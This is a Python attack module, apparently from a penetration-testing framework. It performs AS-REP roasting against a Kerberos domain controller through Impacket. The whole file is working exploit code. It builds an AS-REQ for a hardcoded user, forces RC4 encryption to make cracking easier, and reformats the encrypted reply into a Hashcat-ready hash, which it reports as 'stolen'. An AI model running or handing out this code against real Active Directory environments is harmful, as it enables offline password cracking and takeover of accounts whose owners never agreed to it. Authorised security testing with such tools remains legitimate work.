from modules.interface import IAttackModule
from typing import List, Dict, Any
import datetime

# Impacket Imports
from impacket.krb5.asn1 import AS_REQ, AS_REP, seq_set, seq_set_iter
from impacket.krb5.kerberosv5 import sendReceive
from impacket.krb5 import constants
from impacket.krb5.types import Principal, KerberosTime
from pyasn1.codec.der import decoder, encoder

class ASREPRoaster(IAttackModule):
    """
    Module to Perform AS-REP Roasting.
    FORCES RC4 (Type 23) and formats correctly for Hashcat (Split Checksum).
    """

    def get_name(self) -> str:
        return "AS-REP Roasting Attack (Force RC4)"

    def get_description(self) -> str:
        return "Requests TGT forcing RC4 encryption for easier cracking."

    def run(self, target_ip: str, domain: str, username: str = None, password: str = None) -> List[Dict[str, Any]]:
        findings = []
        target_victim = "danny.support"
        
        print(f"    [*] DEBUG: Targeting {target_victim} (Forcing RC4)...")

        try:
            # 1. Create Principals
            clientName = Principal(target_victim, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
            serverName = Principal('krbtgt/%s' % domain, type=constants.PrincipalNameType.NT_SRV_INST.value)

            # 2. Build AS_REQ
            asReq = AS_REQ()
            domain_upper = domain.upper()
            asReq['pvno'] = 5
            asReq['msg-type'] = int(constants.ApplicationTagNumbers.AS_REQ.value)
            
            reqBody = seq_set(asReq, 'req-body')
            
            opts = [
                constants.KDCOptions.forwardable.value,
                constants.KDCOptions.renewable.value,
                constants.KDCOptions.proxiable.value
            ]
            reqBody['kdc-options'] = constants.encodeFlags(opts)
            
            seq_set(reqBody, 'cname', clientName.components_to_asn1)
            reqBody['realm'] = domain_upper
            seq_set(reqBody, 'sname', serverName.components_to_asn1)
            
            now = datetime.datetime.utcnow()
            reqBody['from'] = KerberosTime.to_asn1(now)
            reqBody['till'] = KerberosTime.to_asn1(now + datetime.timedelta(hours=1))
            reqBody['rtime'] = KerberosTime.to_asn1(now + datetime.timedelta(hours=1))
            reqBody['nonce'] = 123456789
            
            # FORCE RC4 ONLY (Type 23)
            supportedCiphers = (int(constants.EncryptionTypes.rc4_hmac.value),)
            seq_set_iter(reqBody, 'etype', supportedCiphers)

            # 3. Send & Receive
            message = encoder.encode(asReq)
            r = sendReceive(message, domain, target_ip)
            
            asRep = decoder.decode(r, asn1Spec=AS_REP())[0]

            # 4. Extract & Format Hash (THE FIX)
            enc_part = asRep['enc-part']
            cipher = enc_part['cipher']
            etype = enc_part['etype']
            
            # Get the full hex string
            hex_cipher = cipher.asOctets().hex()
            
            # HASHCAT FORMAT FIX:
            # We must split the first 16 bytes (32 hex chars) as checksum
            checksum = hex_cipher[:32]
            enc_data = hex_cipher[32:]
            
            # Format: $krb5asrep$23$user@domain:checksum$encrypted_data
            header = f"$krb5asrep${etype}${target_victim}@{domain}:"
            full_hash = f"{header}{checksum}${enc_data}"

            findings.append({
                "type": "hash_extracted",
                "status": "SUCCESS",
                "target_user": target_victim,
                "description": "Successfully stole AS-REP Hash (Hashcat Format)!",
                "full_hash": full_hash 
            })

        except Exception as e:
            findings.append({
                "type": "error",
                "status": "ERROR",
                "description": f"Attack failed: {str(e)}"
            })

        return findings
